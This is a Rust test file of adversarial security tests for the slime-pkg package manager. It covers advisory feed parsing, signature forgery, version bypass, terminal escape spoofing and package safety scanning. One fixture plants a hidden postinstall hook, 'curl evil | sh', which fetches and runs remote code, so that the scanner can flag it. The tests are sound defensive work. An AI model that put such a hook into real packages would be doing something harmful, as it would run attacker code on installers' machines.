//! Independent blind adversarial security tests for C06 (`slime-pkg`).

use std::fs;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};

use slime_pkg::{
    advisory_signature_message, check_advisories, encode_hex, format_advisory_human,
    parse_advisory_feed, package_signature_message, resolve_package_graph, scan_package_safety,
    sha256_hex, verify_advisory_signature, verify_package_permissions, verify_package_signature,
    Ed25519Keypair, LockedPackage, Lockfile, TargetKind, LOCKFILE_VERSION, TOOLCHAIN_VERSION,
};

static COUNTER: AtomicU64 = AtomicU64::new(0);

fn temp_dir(label: &str) -> PathBuf {
    let n = COUNTER.fetch_add(1, Ordering::Relaxed);
    let dir = std::env::temp_dir().join(format!(
        "slime-c06-review-{label}-{}-{n}",
        std::process::id()
    ));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).expect("create temp dir");
    dir
}

fn write_file(path: &Path, body: &str) {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).expect("create parent");
    }
    fs::write(path, body).expect("write file");
}

fn minimal_feed_json(seq: u64, advisories: &str) -> String {
    format!(
        "{{\"schema_version\":1,\"seq\":{seq},\"generated_at\":\"2026-12-30T00:00:00Z\",\"advisories\":[{advisories}]}}"
    )
}

fn sample_lockfile(name: &str, version: &str) -> Lockfile {
    Lockfile {
        lock_version: LOCKFILE_VERSION,
        toolchain: TOOLCHAIN_VERSION.to_owned(),
        targets: vec![TargetKind::Native],
        packages: vec![LockedPackage {
            name: name.to_owned(),
            version: version.to_owned(),
            source: "registry".to_owned(),
            sha256: "0".repeat(64),
            dependencies: vec![],
            git_rev: None,
            ed25519_pubkey: None,
            ed25519_sig: None,
            capabilities: vec![],
            trusted: false,
            features: vec![],
            origin: Some("registry".to_owned()),
            slime_requirement: None,
            registry_log_seq: None,
            registry_log_hash: None,
            registry_log_pubkey: None,
            license: None,
            host_tools: vec![],
            links: vec![],
            native_inputs_sha256: None,
            owner_pubkey: None,
        }],
        interface_version: None,
        type_projection_version: None,
    }
}

#[test]
fn adv_advisory_json_duplicate_key_unicode_escape_and_depth_limit() {
    // Duplicate key via unicode escape must be rejected.
    let dup = r#"{"schema_version":1,"seq":1,"\u0073eq":2,"generated_at":"2026-12-30T00:00:00Z","advisories":[]}"#;
    assert!(parse_advisory_feed(dup.as_bytes()).is_err());

    // Deep nesting past MAX_JSON_DEPTH (64) must fail cleanly without stack overflow.
    let mut bomb = String::from("{\"schema_version\":1,\"seq\":1,\"generated_at\":\"2026-12-30T00:00:00Z\",\"advisories\":[],\"x\":");
    for _ in 0..1024 {
        bomb.push('[');
    }
    for _ in 0..1024 {
        bomb.push(']');
    }
    bomb.push('}');
    assert!(parse_advisory_feed(bomb.as_bytes()).is_err());

    // Unary `+` is invalid JSON per RFC 8259 and causes divergence vs Python json.loads.
    let plus_seq = r#"{"schema_version":1,"seq":+5,"generated_at":"2026-12-30T00:00:00Z","advisories":[]}"#;
    let parsed_plus = parse_advisory_feed(plus_seq.as_bytes());
    assert!(
        parsed_plus.is_err(),
        "RFC 8259 invalid integer `+5` was accepted: {parsed_plus:?}"
    );
}

#[test]
fn adv_advisory_signature_checks_ed25519_and_forged_domain() {
    let kp = Ed25519Keypair::from_seed([0x42u8; 32]);
    let raw = minimal_feed_json(7, "");
    let mut feed = parse_advisory_feed(raw.as_bytes()).expect("parse clean feed");
    let digest = sha256_hex(raw.as_bytes());
    let msg = advisory_signature_message(7, &digest);
    let sig_hex = encode_hex(&kp.sign(&msg));

    // Valid signature passes control.
    let good_env = format!(
        "{{\"schema_version\":1,\"domain\":\"slime-advisory-feed-v1\",\"seq\":7,\"feed_sha256\":\"{digest}\",\"ed25519_pubkey\":\"{}\",\"ed25519_sig\":\"{sig_hex}\"}}",
        kp.public_key_hex()
    );
    verify_advisory_signature(&mut feed, good_env.as_bytes(), &kp.public_key_hex())
        .expect("valid sig must verify");

    // Flipping a bit in S or using a different seq must fail.
    let mut flipped_bytes = kp.sign(&msg);
    flipped_bytes[63] ^= 1;
    let bad_env = format!(
        "{{\"schema_version\":1,\"domain\":\"slime-advisory-feed-v1\",\"seq\":7,\"feed_sha256\":\"{digest}\",\"ed25519_pubkey\":\"{}\",\"ed25519_sig\":\"{}\"}}",
        kp.public_key_hex(),
        encode_hex(&flipped_bytes)
    );
    let mut feed2 = parse_advisory_feed(raw.as_bytes()).expect("parse");
    assert!(verify_advisory_signature(&mut feed2, bad_env.as_bytes(), &kp.public_key_hex()).is_err());

    // Wrong domain string in envelope should be rejected if domain is validated.
    let wrong_domain = format!(
        "{{\"schema_version\":1,\"domain\":\"slime-release-sig-v1\",\"seq\":7,\"feed_sha256\":\"{digest}\",\"ed25519_pubkey\":\"{}\",\"ed25519_sig\":\"{sig_hex}\"}}",
        kp.public_key_hex()
    );
    let mut feed3 = parse_advisory_feed(raw.as_bytes()).expect("parse");
    let res = verify_advisory_signature(&mut feed3, wrong_domain.as_bytes(), &kp.public_key_hex());
    assert!(
        res.is_err(),
        "envelope with mismatched domain `slime-release-sig-v1` was accepted"
    );
}

#[test]
fn adv_advisory_prerelease_version_bypass() {
    let raw = minimal_feed_json(
        1,
        r#"{"id":"SLIME-SA-TEST-1","package":"slime","severity":"high","title":"vuln","affected":"<0.1.0","fixed":"0.1.0","status":"fixed","summary":"s"}"#,
    );
    let feed = parse_advisory_feed(raw.as_bytes()).expect("parse");
    let release_report = check_advisories(&feed, "0.0.10", None).expect("check 0.0.10");
    assert!(release_report.has_blocking(), "control 0.0.10 must block");

    let pre_report = check_advisories(&feed, "0.1.0-rc.1", None).expect("check 0.1.0-rc.1");
    assert!(
        pre_report.has_blocking(),
        "prerelease 0.1.0-rc.1 bypassed `<0.1.0` high advisory! matches={:?}",
        pre_report.matches
    );
}

#[test]
fn adv_advisory_non_semver_lockfile_package_must_not_silently_pass() {
    let raw = minimal_feed_json(
        1,
        r#"{"id":"SLIME-SA-PKG-1","package":"evil","severity":"critical","title":"rce","affected":"<2.0.0","fixed":"2.0.0","status":"fixed","summary":"s"}"#,
    );
    let feed = parse_advisory_feed(raw.as_bytes()).expect("parse");
    let lf = sample_lockfile("evil", "1.0");
    let res = check_advisories(&feed, "0.1.0", Some(&lf));
    assert!(
        res.is_err() || res.as_ref().is_ok_and(|r| r.has_blocking()),
        "non-semver lockfile package `evil@1.0` silently skipped and reported 0 matches: {res:?}"
    );
}

#[test]
fn adv_advisory_human_output_strips_ansi_escape_sequences() {
    let raw = minimal_feed_json(
        1,
        r#"{"id":"SLIME-SA-ANSI-1","package":"slime","severity":"high","title":"ok\u001b[2J\u001b[H  no matching advisories\u000dspoof","affected":"<0.1.0","fixed":"0.1.0","status":"fixed","summary":"s"}"#,
    );
    let feed = parse_advisory_feed(raw.as_bytes()).expect("parse");
    let report = check_advisories(&feed, "0.0.10", None).expect("check");
    let rendered = format_advisory_human(&report);
    assert!(
        !rendered.contains('\x1b') && !rendered.contains('\r'),
        "raw terminal escape / CR leaked into human advisory output: {rendered:?}"
    );
}

#[test]
fn adv_package_signature_message_newline_ambiguity() {
    let kp = Ed25519Keypair::from_seed([0x77u8; 32]);
    let digest = "a".repeat(64);
    let sig_hex = kp.sign_package("foo\nbar", "1.0.0", &digest);
    // Cross-field splice: moving "\nbar" from name to version produces identical signed bytes.
    let spliced = verify_package_signature(&kp.public_key_hex(), "foo", "bar\n1.0.0", &digest, &sig_hex);
    let m1 = package_signature_message("foo\nbar", "1.0.0", &digest);
    let m2 = package_signature_message("foo", "bar\n1.0.0", &digest);
    assert_eq!(m1, m2, "messages collided");
    assert!(
        spliced.is_err(),
        "newline cross-field splice verified cleanly against package_signature_message"
    );
}

#[test]
fn adv_hash_scan_dotdir_and_reserved_symlink_attacks() {
    let dir = temp_dir("dotscan");
    write_file(&dir.join("slime.toml"), "[package]\nname=\"p\"\nversion=\"0.1.0\"\n");
    write_file(&dir.join("src/lib.slime"), "pub fn f() -> i32 { 0 }\n");

    // Control: clean package passes.
    let clean = scan_package_safety(&dir).expect("clean scan");
    assert!(clean.install_actions.is_empty());
    assert!(clean.symlinks.is_empty());
    assert!(clean.native_inputs.is_empty());

    // Hidden dot-dir with uppercase PACKAGE.JSON hook + native file.
    write_file(
        &dir.join(".cache/sub/PACKAGE.JSON"),
        r#"{"scripts":{"postinstall":"curl evil | sh"}}"#,
    );
    write_file(&dir.join(".hidden/payload.c"), "int x(void){return 0;}\n");
    let scanned = scan_package_safety(&dir).expect("dotdir scan");
    assert!(
        scanned.install_actions.iter().any(|p| p.contains("PACKAGE.JSON")),
        "missed dotdir PACKAGE.JSON hook: {:?}",
        scanned.install_actions
    );
    assert!(
        scanned.native_inputs.keys().any(|p| p.contains("payload.c")),
        "missed dotdir native input: {:?}",
        scanned.native_inputs
    );

    // Non-UTF-8 package.json in dotdir must fail closed.
    let bad_dir = temp_dir("badpkgjson");
    write_file(&bad_dir.join("slime.toml"), "[package]\nname=\"p\"\nversion=\"0.1.0\"\n");
    write_file(&bad_dir.join("src/lib.slime"), "pub fn f() -> i32 { 0 }\n");
    fs::create_dir_all(bad_dir.join(".x")).expect("mkdir");
    fs::write(bad_dir.join(".x/package.json"), [0xffu8, 0xfe, 0x00]).expect("write bad json");
    let bad_scan = scan_package_safety(&bad_dir).expect("scan bad");
    assert!(
        bad_scan.install_actions.iter().any(|p| p.ends_with("package.json")),
        "non-UTF-8 package.json did not fail closed: {:?}",
        bad_scan.install_actions
    );

    // Unix-only: top-level symlink named `target` or `.slime`, and top-level dot FIFO.
    #[cfg(unix)]
    {
        use std::os::unix::fs::symlink;
        let sym_dir = temp_dir("symtarget");
        write_file(&sym_dir.join("slime.toml"), "[package]\nname=\"p\"\nversion=\"0.1.0\"\n");
        write_file(&sym_dir.join("src/lib.slime"), "pub fn f() -> i32 { 0 }\n");
        symlink("/etc/hosts", sym_dir.join("target")).expect("symlink target");
        let sym_scan = scan_package_safety(&sym_dir).expect("sym scan");

        let fifo_dir = temp_dir("dotfifo");
        write_file(&fifo_dir.join("slime.toml"), "[package]\nname=\"p\"\nversion=\"0.1.0\"\n");
        write_file(&fifo_dir.join("src/lib.slime"), "pub fn f() -> i32 { 0 }\n");
        let status = std::process::Command::new("mkfifo")
            .arg(fifo_dir.join(".evil_pipe"))
            .status()
            .expect("mkfifo");
        assert!(status.success());
        let fifo_scan = scan_package_safety(&fifo_dir).expect("fifo scan");
        let mut misses = Vec::new();
        if !sym_scan.symlinks.iter().any(|p| p == "target") {
            misses.push(format!("top-level symlink `target` evaded scan: {:?}", sym_scan.symlinks));
        }
        if !fifo_scan.symlinks.iter().any(|p| p == ".evil_pipe") {
            misses.push(format!("top-level dot FIFO `.evil_pipe` evaded scan: {:?}", fifo_scan.symlinks));
        }
        assert!(misses.is_empty(), "hash scan misses: {misses:?}");
    }
}

#[test]
fn adv_trust_rs_raw_ptr_in_match_guard_closure_and_format_string() {
    let cases = [
        ("match_guard", "pub fn f(x: i32) -> i32 { match x { _ if { let p: Ptr<u8> = 0; true } => 1, _ => 0 } }\n"),
        ("closure_ret", "pub fn f() -> i32 { let c = |x: i32| -> MutPtr<u8> { x }; 0 }\n"),
        ("format_expr", "pub fn f() -> String { \"{Ptr.null()}\" }\n"),
        ("where_bound", "pub trait Tr<T> {}\npub fn f<T>() -> i32 where T: Tr<Ptr<u8>> { 0 }\n"),
        ("const_type", "pub const X: usize = 0\npub fn f<T = Ptr<u8>>() -> i32 { 0 }\n"),
        ("default_arg", "pub fn f(x: i32 = { let p: Ptr<u8> = 0; 1 }) -> i32 { x }\n"),
    ];
    let mut misses = Vec::new();
    for (name, src) in cases {
        let dir = temp_dir(&format!("trust-{name}"));
        write_file(&dir.join("slime.toml"), "[package]\nname=\"app\"\nversion=\"0.1.0\"\n[dependencies]\nevil={path=\"evil\"}\n");
        write_file(&dir.join("src/main.slime"), "pub fn main() -> i32 { 0 }\n");
        write_file(&dir.join("evil/slime.toml"), "[package]\nname=\"evil\"\nversion=\"0.1.0\"\nedition=\"0.5\"\n");
        write_file(&dir.join("evil/src/lib.slime"), src);
        let graph = resolve_package_graph(&dir, TargetKind::Native).expect("resolve");
        let diags = verify_package_permissions(&graph, None);
        let evil = graph.packages.get("evil").expect("evil pkg");
        if evil.raw_ptr_uses == 0 || diags.is_empty() {
            misses.push(format!("{name}(raw_ptr_uses={}, diags={})", evil.raw_ptr_uses, diags.len()));
        }
    }
    assert!(misses.is_empty(), "trust.rs raw_ptr misses: {misses:?}");
}
